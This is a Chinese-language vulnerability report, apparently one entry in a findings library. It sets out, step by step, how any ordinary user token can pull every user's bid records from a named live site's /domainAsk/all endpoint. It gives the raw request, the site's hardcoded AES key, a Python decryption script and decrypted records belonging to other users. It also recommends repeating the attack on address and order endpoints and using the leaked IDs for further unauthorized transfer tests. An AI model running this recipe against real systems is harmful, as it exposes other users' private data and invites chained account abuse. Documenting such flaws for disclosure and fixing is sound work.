# nanac POST /domainAsk/all：只校验登录、不校验归属 → 全站叫价记录批量导出

## 0. 一句话

任意普通用户（admin=false）的 Bearer token 即可调用 `POST /domainAsk/all`。当 body 不带 `query` 时，后端**不按会话用户过滤**，直接返回全站叫价（求购）记录；响应只是 AES-128-ECB 密文，密钥硬编码在前端 bundle 中，属于纯混淆，不是访问控制。

## 1. 前置条件

- 目标 `https://nanac.memenana.com` 可达（有本机代理时 `--noproxy '*'`，固定 `--http1.1`）。
- 任意普通用户有效 Bearer accessToken（admin=false 即可）。
- AES-128-ECB key 从目标首页引用的 `/static/js/*.js` 或懒加载 chunk 现取（32 位 hex；本目标实测 `6DF3AE10ADB6B41405DE92C1300CEA6A`，复现时以当次 bundle 为准）。
- 响应体形态是 `"<hex>"` 字符串，需 hex 解码后做 AES-128-ECB/PKCS7 解密。

## 2. 请求

### 2.1 阳性（缺省 query → 全表）

```http
POST /domainAsk/all HTTP/2
Host: nanac.memenana.com
Authorization: Bearer <REDACTED>
Content-Type: application/json

{}
```
→ `HTTP 200`，13986 字节，`application/json;charset=UTF-8`，正文为 `"<hex>"` 密文。

### 2.2 解密

```python
import binascii
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

key = bytes.fromhex("<32位hex key>")
ct = binascii.unhexlify(open("resp.hex").read().strip().strip('"'))
pt = unpad(AES.new(key, AES.MODE_ECB).decrypt(ct), 16)
print(pt.decode())
```

明文示例（敏感值已按需截断）：

```json
{"content":[
  {"id":"55857952","userId":"38632813","assetId":"1337509","offerType":1,
   "ownerId":"17533374","price":0.07,"name":"Ape-nana","status":"CANCELLED",...}
],"totalElements":"10","pageSize":10}
```

10/10 条记录 `userId` 全部为 `38632813`，而调用者 uid=38612815（`GET /user/my` 确认），**无一条属于调用者**。

### 2.3 阴性对照（去掉鉴权头）

同 URL 同 body 去掉 `Authorization` → `HTTP 401`，845 字节统一 401 页。

### 2.4 过滤对照

body `{"query":{"status":"ASKING"}}` → `totalElements=0`，说明 `query.status` 过滤本身生效，**缺省 query 才是全表返回**。

## 3. 判据

1. 200 且解密后 `content` 中的 `userId` 与调用者不一致；多条记录全属他人；
2. 无 Authorization 时统一 401 → 说明是「已登录但缺归属过滤」，不是公开接口；
3. 加 `query.status` 后结果集缩小 → 证明缺省 query 时未施加任何业务过滤；
4. `GET /user/my` 返回 `admin:false` → 普通用户即可，无需管理员角色。

## 4. 失败常见原因

- 401 / 845B 统一页：token 缺失/过期，或没带 `Authorization: Bearer`。
- 解密乱码：key 取错（每个构建/模块可能有不同 key），或误用 CBC；确认是 hex key + AES-128-ECB + PKCS7。
- 返回 0 条：body 里带了 `query` 过滤条件；先发 `{}`。
- 请求体字段名不对：本族接口用 Jackson PageQuery（`page`/`size`/`sort`/`query`），字段名从生产 bundle 或同类接口报错反推，不要猜。

## 5. 影响与后续

- 泄露全站用户的求购意向、报价、藏品/资产 id、昵称等，属跨用户业务数据批量读取。
- 同族列表接口普遍存在同类缺陷（见同库 `/mintOrder/all`、`/userAddress/all`、`/order/all` 等条目），应逐个用「缺省 query 发 `{}`」的方式复测。
- 叫价记录可作为后续「代付/开箱/转移」类越权测试的 id 与目标账户来源。